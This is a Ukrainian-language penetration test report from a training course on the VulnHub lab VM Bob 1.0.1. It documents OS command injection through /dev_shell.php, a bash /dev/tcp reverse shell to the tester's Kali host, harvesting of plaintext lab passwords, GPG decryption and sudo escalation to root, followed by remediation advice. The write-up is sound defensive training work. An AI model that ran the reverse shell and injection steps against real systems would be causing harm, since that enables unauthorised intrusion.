# Звіт про тестування на проникнення: Bob 1.0.1

13 грудня 2026 · @andriimikheyenko-afk

## Титульні дані та Executive Summary

| Поле | Значення |
| --- | --- |
| Об'єкт тестування | Віртуальна машина Bob 1.0.1 (VulnHub), навчальний стенд |
| Замовник | SoftServe, курс "Cybersecurity Advanced" |
| Виконавець | andriimikheyenko |
| Тип тесту | Black box (відомий лише діапазон мережі) |
| Період тестування | грудень 2026 |
| Версія звіту | 1.0 |
| Гриф | Для навчального використання |

Загальний рівень ризику — **критичний**: неавтентифікований зловмисник із мережі отримує виконання команд на сервері через вразливу вебформу `/dev_shell.php`, а далі через облікові дані, залишені у відкритому вигляді в домашніх каталогах, і надмірні sudo-права підвищує привілеї до **root**.

Мета тесту — перевірити, чи може зовнішній порушник отримати root-доступ до цільової машини. Мету досягнуто: отримано shell під `www-data`, зібрано паролі користувачів, розшифровано GPG-файл із паролем користувача `bob` та отримано повний root-доступ (`uid=0`). Виявлено вісім знахідок: одну критичну, три високі, дві середні та дві низькі.

| Критичність | Кількість |
| --- | --- |
| Критична | 1 |
| Висока | 3 |
| Середня | 2 |
| Низька | 2 |

Ключові рекомендації для керівництва:

1. Усунути ін'єкцію команд ОС у `/dev_shell.php` — не передавати користувацький ввід у системний інтерпретатор; фільтр за «чорним списком» не є захистом.
2. Прибрати облікові дані, що зберігаються у відкритому вигляді в домашніх каталогах і в доступних вебсерверу файлах.
3. Переглянути конфігурацію `sudo`: прибрати надмірні права для `www-data` та `bob`, застосувати принцип найменших привілеїв.

## Область тестування та обмеження

Тестування обмежено однією віртуальною машиною в ізольованій лабораторній мережі; атакуюча машина — Kali Linux.

| Параметр | Значення |
| --- | --- |
| Мережа, що сканувалась | 192.168.9.0/24 |
| Цільовий хост | 192.168.9.89 |
| Атакуюча машина | Kali Linux (192.168.9.97) |
| Дозволені дії | Сканування, аналіз вебдодатку, ін'єкція команд, використання облікових даних, локальне підвищення привілеїв |
| Заборонені дії | Атаки на відмову в обслуговуванні, дії поза лабораторною мережею |
| Авторизація | Навчальне завдання; тестування проводиться виключно на власному стенді |

Обмеження: тест виконувався в одному сеансі, без перевірки стійкості до виявлення (немає SIEM/IDS), а результати стосуються лише стану образу на момент тестування.

## Методологія та інструменти

Тестування виконано за фазами стандарту PTES (Penetration Testing Execution Standard); оцінка критичності — за CVSS v3.1.

| Фаза PTES | Що виконано | Інструменти |
| --- | --- | --- |
| Збір інформації | Виявлення хоста та відкритих сервісів, аналіз вебдодатку та robots.txt | netdiscover, nmap, браузер |
| Аналіз вразливостей | Тестування форми `/dev_shell.php` на ін'єкцію команд | браузер |
| Експлуатація | Отримання reverse shell через ін'єкцію команд | netcat, bash |
| Post-exploitation | Пошук облікових даних, декодування підказки, розшифровка GPG, підвищення до root | find, cat, gpg, su, sudo |
| Звітність | Складання цього звіту | Markdown, GitHub |

## Підсумок знахідок

Виявлено вісім знахідок, які разом утворюють ланцюг від анонімного мережевого доступу до root.

| ID | Назва | Критичність | CVSS v3.1 | Актив | Статус |
| --- | --- | --- | --- | --- | --- |
| F-01 | SSH на нестандартному порту (security by obscurity) | Низька | 3.1 | 192.168.9.89:25468 | Відкрито |
| F-02 | robots.txt розкриває чутливі службові шляхи | Низька | 3.7 | 192.168.9.89:80 | Відкрито |
| F-03 | Неавтентифікована ін'єкція команд ОС у `/dev_shell.php` | Критична | 9.8 | 192.168.9.89:80 | Відкрито |
| F-04 | Недостатня фільтрація вводу (обхід «чорного списку») | Середня | 5.3 | /dev_shell.php | Відкрито |
| F-05 | Небезпечна конфігурація `sudo` для `www-data` | Висока | 7.8 | обліковий запис www-data | Відкрито |
| F-06 | Паролі у відкритому вигляді в домашніх каталогах | Висока | 7.5 | /home/bob, /home/elliot | Відкрито |
| F-07 | Парольна фраза GPG виводиться з підказки у файловій системі | Середня | 6.5 | /home/bob/Documents | Відкрито |
| F-08 | Надмірні sudo-права користувача `bob` (повний root) | Висока | 8.8 | обліковий запис bob | Відкрито |

## Хронологія та шлях атаки

Корінь компрометації — вразлива до ін'єкції команд вебформа `/dev_shell.php`, що дає неавтентифікований доступ до оболонки. Далі облікові дані у відкритому вигляді, підказка для розшифровки GPG та надмірні sudo-права послідовно ведуть до повного root.

1. **Розвідка.** `netdiscover -r 192.168.9.0/24` виявив цільовий хост `192.168.9.89`; `nmap -sC -sV -p-` показав відкриті порти **80** (Apache httpd 2.4.25) та **25468** (OpenSSH 7.4p1 — SSH перенесено зі стандартного 22). У виводі `http-robots.txt` — чотири заборонені шляхи: `/login.php`, `/dev_shell.php`, `/lat_memo.html`, `/passwords.html`.

   ![netdiscover та nmap: порти 80 і 25468](screenshots/01-netdiscover.png)

2. **Веб-розвідка.** Перегляд `robots.txt` підтвердив службові шляхи (F-02). Серед них — `/dev_shell.php`, вебформа з полем `Command` та блоком `Output`.

   ![robots.txt із чутливими шляхами](screenshots/02-web-robots.png)
   ![Форма dev_shell.php](screenshots/03-dev_shell.png)

3. **Перевірка ін'єкції команд.** У полі `Command` команди `id` та `whoami` виконались, повернувши `uid=33(www-data)` та `www-data` — підтверджено виконання команд ОС (F-03). Команда `pwd` повернула `Get out skid lol` — отже, форма має фільтр за «чорним списком» слів, який блокує лише частину команд (F-04).

   ![Ін'єкція команд: id/whoami працюють, pwd заблоковано фільтром](screenshots/04-cmd-injection-id.png)

4. **Початковий доступ (reverse shell).** На Kali відкрито слухач `nc -lvnp 4444`; у форму передано `bash -c 'bash -i >& /dev/tcp/192.168.9.97/4444 0>&1'`. Фільтр цю конструкцію пропустив — отримано інтерактивну оболонку `www-data@Milburg-High` (F-03).

   ![Отриманий reverse shell під www-data](screenshots/05-reverse-shell.png)

5. **Розвідка привілеїв і файлової системи.** `sudo -l` показав, що `www-data` має небезпечні sudo-права без пароля: `(ALL) NOPASSWD: /usr/bin/service apache2 *` та `(root) NOPASSWD: /bin/systemctl start ssh` (F-05). `ls -la /home` розкрив користувачів **bob, elliot, jc, seb**.

   ![sudo -l для www-data та список /home](screenshots/06-home-enum.png)

6. **Збір облікових даних.** У `/home/bob/.old_passwordfile.html` знайдено паролі у відкритому вигляді: `jc:Qwerty` та `seb:T1tanium_Pa$$word_Hack3rs_Fear_M3` (F-06).

   ![Паролі у .old_passwordfile.html](screenshots/07-creds.png)

7. **Файли bob і elliot.** У `/home/bob/Documents` виявлено зашифрований `login.txt.gpg`, `staff.txt` і каталог `Secret/`. У `/home/elliot/theadminisdumb.txt` — записка, у якій elliot прямо вказує власний новий пароль: `elliot:theadminisdumb` (F-06).

   ![login.txt.gpg у Documents](screenshots/08-gpg-hint.png)
   ![Записка elliot із паролем](screenshots/09-elliot-note.png)

8. **Підказка для GPG.** У `/home/bob/Documents/Secret/Keep_Out/Not_Porn/No_Lookie_In_Here/notes.sh` — список «нотаток». Перші літери рядків утворюють акростих: **H**arry, **A**re, **R**ight, **P**eople, **O**hhh, **C**ucumber, **R**est, **A**re, **T**ime, **E**veryone, **S**ticky → **HARPOCRATES** (парольна фраза) (F-07).

   ![notes.sh: акростих HARPOCRATES](screenshots/10-gpg-passphrase-hint.png)

9. **Розшифровка GPG.** Файл скопійовано в `/tmp` і розшифровано: `gpg --homedir /tmp --batch --yes --passphrase 'HARPOCRATES' -d login.txt.gpg` → пароль користувача `bob`: **b0bcat_** (F-07).

   ![Розшифрований пароль bob:b0bcat_](screenshots/11-gpg-decrypted.png)

10. **Підвищення привілеїв до root.** `su bob` з паролем `b0bcat_` дав сесію `bob` (групи включають `sudo`). `sudo -l` показав `(ALL : ALL) ALL` — користувач `bob` має повні права root (F-08). `sudo -i` дав **root-сесію (`uid=0`)**.

    ![su bob, sudo -l (ALL:ALL ALL) та перехід у root](screenshots/12-su-bob-sudo-root.png)

11. **Фінал.** Мету досягнуто — отримано повний контроль над системою (`root@Milburg-High`, `uid=0`).

    ![Root-доступ та виявлений аліас cat](screenshots/13-root-flag.png)

## Мапінг на MITRE ATT&CK

Відповідність реальних дій тактикам і технікам MITRE ATT&CK (Enterprise).

| Тактика | Техніка (ID) | Крок / команда |
| --- | --- | --- |
| Reconnaissance | Active Scanning (T1595) | `netdiscover -r 192.168.9.0/24` |
| Discovery | Network Service Discovery (T1046) | `nmap -sC -sV -p- 192.168.9.89` |
| Reconnaissance | Gather Victim Host Information (T1592) | перегляд `robots.txt`, сторінок вебдодатку |
| Initial Access | Exploit Public-Facing Application (T1190) | ін'єкція команд ОС у формі `/dev_shell.php` |
| Execution | Command and Scripting Interpreter: Unix Shell (T1059.004) | `bash -c 'bash -i >& /dev/tcp/192.168.9.97/4444 0>&1'` |
| Discovery | System Owner/User Discovery (T1033) | `id`, `whoami` |
| Discovery | Account Discovery: Local Account (T1087.001) | `ls -la /home` |
| Discovery | File and Directory Discovery (T1083) | `ls -la`, `find /home -type f ...` |
| Credential Access | Unsecured Credentials: Credentials In Files (T1552.001) | `.old_passwordfile.html`, `theadminisdumb.txt`, `login.txt.gpg` |
| Credential Access | Deobfuscate/Decode Files or Information (T1140) | `gpg --passphrase 'HARPOCRATES' -d login.txt.gpg` |
| Privilege Escalation | Valid Accounts: Local Accounts (T1078.003) | `su bob` (пароль `b0bcat_`) |
| Privilege Escalation | Abuse Elevation Control Mechanism: Sudo and Sudo Caching (T1548.003) | `sudo -i` (bob має `ALL:ALL ALL`) |

## Детальний опис знахідок

### F-01. SSH на нестандартному порту (security by obscurity)

**Критичність:** Низька | **CVSS v3.1:** 3.1 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.89:25468

**Опис.** Служба OpenSSH перенесена зі стандартного порту 22 на 25468. Зміна порту ускладнює автоматичне сканування, але не є засобом захисту — сервіс легко виявляється повним скануванням портів (`nmap -p-`).

**Вплив.** Створює хибне відчуття захищеності; не перешкоджає цілеспрямованому зловмиснику.

**Кроки відтворення:**

1. `nmap -sC -sV -p- 192.168.9.89`
2. У виводі побачити `25468/tcp open ssh OpenSSH 7.4p1`

**Докази:**

![nmap: SSH на порту 25468](screenshots/01-netdiscover.png)

**Рекомендації:** не покладатися на зміну порту як на захист; застосувати автентифікацію за ключами, fail2ban, обмеження доступу за IP.

**Посилання:** [CWE-656](https://cwe.mitre.org/data/definitions/656.html) (Reliance on Security Through Obscurity), [OWASP Top 10 A05:2021](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)

---

### F-02. robots.txt розкриває чутливі службові шляхи

**Критичність:** Низька | **CVSS v3.1:** 3.7 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.89:80

**Опис.** Файл `robots.txt` перелічує шляхи `/login.php`, `/dev_shell.php`, `/lat_memo.html`, `/passwords.html`. Замість приховування він фактично вказує зловмиснику на цікаві сторінки, зокрема на вразливу `/dev_shell.php`.

**Вплив.** Полегшує розвідку та пошук точки входу — зловмисник одразу отримує список службових ресурсів.

**Кроки відтворення:**

1. Відкрити `http://192.168.9.89/robots.txt`
2. Переглянути перелік `Disallow`

**Докази:**

![robots.txt](screenshots/02-web-robots.png)

**Рекомендації:** не розміщувати чутливі шляхи в `robots.txt`; контроль доступу забезпечувати автентифікацією та авторизацією, а не приховуванням.

**Посилання:** [CWE-200](https://cwe.mitre.org/data/definitions/200.html) (Exposure of Sensitive Information), [OWASP Top 10 A05:2021](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)

---

### F-03. Неавтентифікована ін'єкція команд ОС у `/dev_shell.php`

**Критичність:** Критична | **CVSS v3.1:** 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) **Уражений актив:** 192.168.9.89:80 (`/dev_shell.php`)

**Опис.** Вебформа `/dev_shell.php` передає користувацький ввід безпосередньо в системний інтерпретатор без належної валідації. Це дозволяє будь-якому неавтентифікованому користувачу виконувати довільні команди ОС на сервері від імені `www-data`.

**Вплив.** Повне віддалене виконання коду без автентифікації: отримання інтерактивної оболонки, читання файлів, подальше підвищення привілеїв до root.

**Кроки відтворення:**

1. Відкрити `http://192.168.9.89/dev_shell.php`
2. У полі `Command` виконати `id` → `uid=33(www-data)`
3. На Kali: `nc -lvnp 4444`
4. У формі передати `bash -c 'bash -i >& /dev/tcp/192.168.9.97/4444 0>&1'`
5. Отримати reverse shell під `www-data`

**Докази:**

![Ін'єкція команд id/whoami](screenshots/04-cmd-injection-id.png)
![Reverse shell під www-data](screenshots/05-reverse-shell.png)

**Рекомендації:** не передавати користувацький ввід у системні команди; якщо виконання потрібне — суворий allowlist, екранування, ізоляція; за можливості прибрати функціонал повністю.

**Посилання:** [CWE-78](https://cwe.mitre.org/data/definitions/78.html) (OS Command Injection), [OWASP Top 10 A03:2021](https://owasp.org/Top10/A03_2021-Injection/)

---

### F-04. Недостатня фільтрація вводу (обхід «чорного списку»)

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N) **Уражений актив:** `/dev_shell.php`

**Опис.** Форма намагається блокувати частину команд за «чорним списком» (наприклад, `pwd` повертає `Get out skid lol`), але підхід принципово ненадійний: дозволені конструкції (`bash -c ...`) дають повний обхід фільтра.

**Вплив.** Створює ілюзію захисту, але не перешкоджає виконанню довільних команд (див. F-03).

**Кроки відтворення:**

1. У формі виконати `pwd` → `Get out skid lol` (заблоковано)
2. Виконати `id` → працює; `bash -c '...'` → повний обхід

**Докази:**

![pwd заблоковано, інші команди працюють](screenshots/04-cmd-injection-id.png)

**Рекомендації:** відмовитися від фільтрації за «чорним списком» на користь allowlist; краще — усунути саму можливість виконання команд (див. F-03).

**Посилання:** [CWE-184](https://cwe.mitre.org/data/definitions/184.html) (Incomplete List of Disallowed Inputs), [OWASP Top 10 A03:2021](https://owasp.org/Top10/A03_2021-Injection/)

---

### F-05. Небезпечна конфігурація `sudo` для `www-data`

**Критичність:** Висока | **CVSS v3.1:** 7.8 (AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) **Уражений актив:** обліковий запис www-data

**Опис.** Непривілейований сервісний обліковий запис `www-data` має sudo-права без пароля: `(ALL) NOPASSWD: /usr/bin/service apache2 *` та `(root) NOPASSWD: /bin/systemctl start ssh`. Шаблон з підстановкою (`*`) у `service apache2 *` та керування системними службами від root розширюють поверхню атаки й можуть використовуватись для ескалації.

**Вплив.** Надає сервісному акаунту зайві привілеї root-рівня; у поєднанні з іншими слабкими місцями полегшує закріплення та підвищення привілеїв.

**Кроки відтворення:**

1. У shell під `www-data` виконати `sudo -l`
2. Побачити записи `NOPASSWD` для `service apache2 *` та `systemctl start ssh`

**Докази:**

![sudo -l для www-data](screenshots/06-home-enum.png)

**Рекомендації:** застосувати принцип найменших привілеїв; прибрати підстановки (`*`) з правил sudo; не надавати сервісним акаунтам прав root без крайньої потреби.

**Посилання:** [CWE-250](https://cwe.mitre.org/data/definitions/250.html) (Execution with Unnecessary Privileges), [CWE-732](https://cwe.mitre.org/data/definitions/732.html), [OWASP Top 10 A01:2021](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)

---

### F-06. Паролі у відкритому вигляді в домашніх каталогах

**Критичність:** Висока | **CVSS v3.1:** 7.5 (AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N) **Уражений актив:** /home/bob, /home/elliot

**Опис.** У файлах домашніх каталогів зберігаються паролі у відкритому вигляді: `/home/bob/.old_passwordfile.html` (`jc:Qwerty`, `seb:T1tanium_Pa$$word_Hack3rs_Fear_M3`) та `/home/elliot/theadminisdumb.txt` (пароль elliot — `theadminisdumb`). Файли читаються непривілейованим `www-data`.

**Вплив.** Зловмисник з мінімальним доступом збирає дійсні облікові дані кількох користувачів, що веде до бокового переміщення та підвищення привілеїв.

**Кроки відтворення:**

1. `cat /home/bob/.old_passwordfile.html`
2. `cat /home/elliot/theadminisdumb.txt`

**Докази:**

![.old_passwordfile.html](screenshots/07-creds.png)
![Записка elliot](screenshots/09-elliot-note.png)

**Рекомендації:** не зберігати паролі у відкритому вигляді; використовувати менеджер секретів; обмежити права доступу до файлів; провести ротацію всіх розкритих паролів.

**Посилання:** [CWE-312](https://cwe.mitre.org/data/definitions/312.html) (Cleartext Storage of Sensitive Information), [CWE-522](https://cwe.mitre.org/data/definitions/522.html), [OWASP Top 10 A02:2021](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)

---

### F-07. Парольна фраза GPG виводиться з підказки у файловій системі

**Критичність:** Середня | **CVSS v3.1:** 6.5 (AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N) **Уражений актив:** /home/bob/Documents

**Опис.** Пароль користувача `bob` зберігається у зашифрованому `login.txt.gpg`, однак поряд у файловій системі лежить підказка — скрипт `notes.sh`, перші літери рядків якого утворюють парольну фразу `HARPOCRATES`. Зашифрований файл доступний `www-data`, а фраза відновлюється без злому.

**Вплив.** Шифрування знецінюється: зловмисник розшифровує файл і отримує пароль `bob:b0bcat_`, що є ключовою ланкою до root.

**Кроки відтворення:**

1. Прочитати `notes.sh` → акростих `HARPOCRATES`
2. `gpg --homedir /tmp --batch --yes --passphrase 'HARPOCRATES' -d login.txt.gpg`
3. Отримати `bob:b0bcat_`

**Докази:**

![notes.sh із акростихом](screenshots/10-gpg-passphrase-hint.png)
![Розшифрований пароль](screenshots/11-gpg-decrypted.png)

**Рекомендації:** не зберігати підказки до паролів/ключів у доступних файлах; використовувати стійкі парольні фрази; обмежити доступ до зашифрованих контейнерів.

**Посилання:** [CWE-321](https://cwe.mitre.org/data/definitions/321.html) (Use of Hard-coded Cryptographic Key) / [CWE-522](https://cwe.mitre.org/data/definitions/522.html) (Insufficiently Protected Credentials), [OWASP Top 10 A02:2021](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)

---

### F-08. Надмірні sudo-права користувача `bob` (повний root)

**Критичність:** Висока | **CVSS v3.1:** 8.8 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) **Уражений актив:** обліковий запис bob

**Опис.** Користувач `bob` має конфігурацію `sudo` `(ALL : ALL) ALL`, тобто право виконувати будь-яку команду від root. Отримавши пароль `bob` (через F-07), зловмисник одразу стає адміністратором.

**Вплив.** Повна компрометація системи: читання, зміна та видалення будь-яких даних, закріплення в системі.

**Кроки відтворення:**

1. `su bob` (пароль `b0bcat_`)
2. `sudo -l` → `(ALL : ALL) ALL`
3. `sudo -i` → `uid=0(root)`

**Докази:**

![su bob, sudo -l та root](screenshots/12-su-bob-sudo-root.png)
![Root-сесія](screenshots/13-root-flag.png)

**Рекомендації:** застосувати принцип найменших привілеїв у `sudoers`; обмежити перелік дозволених команд; журналювати використання sudo; не надавати повний `ALL` звичайним користувачам.

**Посилання:** [CWE-269](https://cwe.mitre.org/data/definitions/269.html) (Improper Privilege Management), [OWASP Top 10 A01:2021](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)

## Рекомендації та план усунення

| № | Знахідка | Рекомендація | Пріоритет | Термін |
| --- | --- | --- | --- | --- |
| 1 | F-03, F-04 | Усунути ін'єкцію команд у `/dev_shell.php`; прибрати функціонал або allowlist | Критичний | Негайно |
| 2 | F-08 | Прибрати `(ALL:ALL) ALL` для bob, застосувати найменші привілеї | Критичний | Негайно |
| 3 | F-06 | Прибрати паролі у відкритому вигляді, ротація всіх розкритих | Високий | 7 днів |
| 4 | F-05 | Переглянути sudo для www-data, прибрати підстановки/зайві права | Високий | 7 днів |
| 5 | F-07 | Прибрати підказки до парольних фраз; обмежити доступ до GPG-файлів | Середній | 30 днів |
| 6 | F-02 | Прибрати чутливі шляхи з robots.txt | Низький | 30 днів |
| 7 | F-01 | SSH: ключова автентифікація, fail2ban, обмеження за IP | Низький | 30 днів |

Порядок визначено за комбінацією критичності й простоти усунення: пункти 1–2 закривають найкоротший шлях (неавтентифіковане RCE та надмірні sudo-права для bob), далі усуваються ланки, що живлять ланцюг атаки.

## Висновки та критерії ретесту

Ціль тестування досягнута повністю: отримано повний root-доступ (`uid=0`). Причиною стала не одна вразливість, а ланцюг слабких місць — неавтентифікована ін'єкція команд у вебформі, облікові дані у відкритому вигляді, підказка до парольної фрази GPG поряд із зашифрованим файлом та надмірні sudo-права користувача `bob`. Усунення лише однієї ланки знизило б ризик, але не усунуло б шлях до root повністю.

Ретест вважається успішним, якщо:

- форма `/dev_shell.php` не дозволяє виконання довільних команд ОС;
- `sudo -l` для `www-data` і `bob` не містить надмірних прав (`ALL`, підстановки, `NOPASSWD` на керування службами);
- у домашніх каталогах і файлах, доступних вебсерверу, немає паролів у відкритому вигляді;
- поряд із зашифрованими контейнерами відсутні підказки до парольних фраз.

Рекомендований термін повторної перевірки — після виконання пунктів 1–3 плану усунення, орієнтовно протягом 14 днів з моменту подання цього звіту.

## Додатки

### A. Використані команди

```sh
# Розвідка мережі та сервісів
sudo netdiscover -r 192.168.9.0/24
sudo nmap -sC -sV -p- 192.168.9.89      # 80 (Apache 2.4.25), 25468 (OpenSSH 7.4p1)

# Веб-розвідка
# http://192.168.9.89/robots.txt → /login.php /dev_shell.php /lat_memo.html /passwords.html
# http://192.168.9.89/dev_shell.php → форма Command

# Перевірка ін'єкції команд (у полі Command)
id            # uid=33(www-data)
whoami        # www-data
pwd           # "Get out skid lol" (фільтр за чорним списком)

# Reverse shell
# на Kali:
nc -lvnp 4444
# у формі dev_shell.php:
bash -c 'bash -i >& /dev/tcp/192.168.9.97/4444 0>&1'

# Розвідка привілеїв і файлів
sudo -l
ls -la /home
cat /home/bob/.old_passwordfile.html    # jc:Qwerty, seb:T1tanium_Pa$$word_Hack3rs_Fear_M3
cat /home/elliot/theadminisdumb.txt     # elliot:theadminisdumb
find /home/bob -type f \( -name "*.gpg" -o -name "*.sh" -o -name "*.txt" \) 2>/dev/null
cat /home/bob/Documents/Secret/Keep_Out/Not_Porn/No_Lookie_In_Here/notes.sh  # акростих HARPOCRATES

# Розшифровка GPG
cp /home/bob/Documents/login.txt.gpg /tmp/
gpg --homedir /tmp --batch --yes --passphrase 'HARPOCRATES' -d /tmp/login.txt.gpg  # bob:b0bcat_

# Підвищення привілеїв
su bob            # пароль b0bcat_
sudo -l           # (ALL : ALL) ALL
sudo -i           # uid=0(root)
```

### B. Перелік інструментів

| Інструмент | Призначення |
| --- | --- |
| netdiscover | Виявлення живих хостів у мережі через ARP |
| nmap | Сканування портів і визначення сервісів |
| браузер | Аналіз вебдодатку, robots.txt, форми dev_shell.php |
| netcat (nc) | Слухач для reverse shell |
| bash | Reverse shell та стабілізація оболонки |
| find / cat | Пошук і читання облікових даних та підказок |
| gpg | Розшифровка login.txt.gpg |
| su / sudo | Підвищення привілеїв до root |

### C. Шкала оцінювання критичності (CVSS v3.1)

| Діапазон CVSS | Критичність |
| --- | --- |
| 9.0 – 10.0 | Критична |
| 7.0 – 8.9 | Висока |
| 4.0 – 6.9 | Середня |
| 0.1 – 3.9 | Низька |

### D. Зібрані облікові дані

| Користувач | Пароль | Джерело |
| --- | --- | --- |
| jc | Qwerty | /home/bob/.old_passwordfile.html |
| seb | T1tanium_Pa$$word_Hack3rs_Fear_M3 | /home/bob/.old_passwordfile.html |
| elliot | theadminisdumb | /home/elliot/theadminisdumb.txt |
| bob | b0bcat_ | login.txt.gpg (фраза HARPOCRATES з notes.sh) |
| root | — | через `sudo -i` від імені bob |

### E. Результат

| Ціль | Розташування | Спосіб отримання |
| --- | --- | --- |
| Доступ www-data | reverse shell | Ін'єкція команд у `/dev_shell.php` |
| Доступ bob | `su bob` | Пароль з розшифрованого `login.txt.gpg` |
| Root (`uid=0`) | `sudo -i` | Надмірні sudo-права bob (`ALL:ALL ALL`) |